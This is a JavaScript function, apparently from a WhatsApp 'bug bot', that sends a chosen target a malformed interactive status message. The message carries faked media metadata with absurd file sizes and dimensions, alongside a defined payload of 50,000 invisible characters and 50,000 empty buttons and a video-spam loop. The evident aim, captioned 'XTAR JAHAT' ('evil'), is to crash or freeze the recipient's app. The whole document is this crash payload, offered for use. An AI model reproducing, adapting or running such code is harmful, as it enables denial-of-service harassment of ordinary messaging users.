async function BenzOffcXtar(sock, target) {
  const CrBZA = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "XTAR JAHAT",
            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
            directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
            mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
            fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
            fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
            fileLength: 999999999,
            mediaKeyTimestamp: "1785637793",
            mimetype: "image/jpeg",
            height: 9999,
            width: 9999,
            caption: "maklo!ยก",
            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgAKAMBIgACEQEDEQH/xAAvAAEAAwEBAQAAAAAAAAAAAAAAAgMEBQYBAQEBAQEAAAAAAAAAAAAAAAAAAgMB/9oADAMBAAIQAxAAAADzL0VRwnekefd8ThLRzuO2/JxNWKr5ZFS+12VFgitnN6HKX8UQ1y6bCz0xiswAP//EACQQAAICAQQBBAMAAAAAAAAAAAECAAMREhMhMVIEQQIgUVJT/9oACAEBAAE/APi9NXgJtVeAgqq8BNmrwE2qvASx8YAGSY6XhM6ADK67rG0k6aZz0ex7EoHrL9ZltulMoMyi8sgY4jNhmycnMFgnqC5AYdAytToLseCJUFstFYfiKoFtidkGFZfWNpgIrl61B4HUrC1EkMfowNm4n8kQmEZioEezJ6ms9Z4jMAARAwZQRN+n+gl/qFNrFeobQScCaz+5Xdob6+X//xAAbEQACAgMBAAAAAAAAAAAAAAABEQACECAhQf/aAAgBAgEBPwB6PFEYa+4pwwkLX//EABsRAAICAwEAAAAAAAAAAAAAAAECABEDICEQ/9oACAEDAQE/ANskB8fqxVNgxlF80//Z"
          }
        }
      }
    }
  };

  const Video = [
    'https://files.catbox.moe/pocidu.mp4',
    'https://files.catbox.moe/03d1i3.mp4',
    'https://files.catbox.moe/i5956l.mp4',
    'https://files.catbox.moe/i5956l.mp4'
  ];

  const random = (arr) => arr[Math.floor(Math.random() * arr.length)];

  const buildMessage = () => ({
    video: { url: random(Video) },
    mimetype: 'video/mp4'
  });

  const sender = async () => {
    await sock.sendMessage(target, buildMessage());
  };

  const runner = async () => {
    for (let i = 0; i < 5; i++) {
      await sender();
    }
  };

  const extraPayload = {
    url: "https://mmg.whatsapp.net/v/t62.15575-24/545932757_821392374146649_3844921663899464720_n.enc?ccb=11-4&oh=01_Q5Aa3AGj0JnyULRqYe4gBwnvliNLa3fa7bD8ImS4lYXFNGCa0Q&oe=6946309C&_nc_sid=5e03e0&mms3=true",
    fileSha256: "fxxvVtTCmZ2Bpm/GEYpFF2GKUzJ8wWVrGY1mCmmh4I4=",
    fileEncSha256: "3xsWx0Y/1pNbWXWh/OG2mt4Ld0FEug25kyZ+lC+UbV4=",
    mediaKey: "uHEU7OghGYVW7IcWjhNlxPeZHNS0qfphvRUcy6+22wo=",
    mimetype: "image/webp",
    height: 9999,
    width: 9999,
    directPath: "/v/t62.15575-24/545932757_821392374146649_3844921663899464720_n.enc?ccb=11-4&oh=01_Q5Aa3AGj0JnyULRqYe4gBwnvliNLa3fa7bD8ImS4lYXFNGCa0Q&oe=6946309C&_nc_sid=5e03e0",
    fileLength: 9999999,
    mediaKeyTimestamp: "1763628089",
    isAnimated: true,
    isLottie: true,
    caption: "XTAR JAHAT",
    contextInfo: {
      quotedMessage: {
        interactiveMessage: {
          body: { text: "\u034F".repeat(50000) },
          nativeFlowMessage: {
            buttons: Array.from({ length: 50000 }, () => ({}))
          }
        }
      }
    }
  };

  const CrbA = generateWAMessageFromContent(target, CrBZA, {});

  await sock.relayMessage(target, CrbA.message, {
    messageId: CrbA.key.id
  });
}
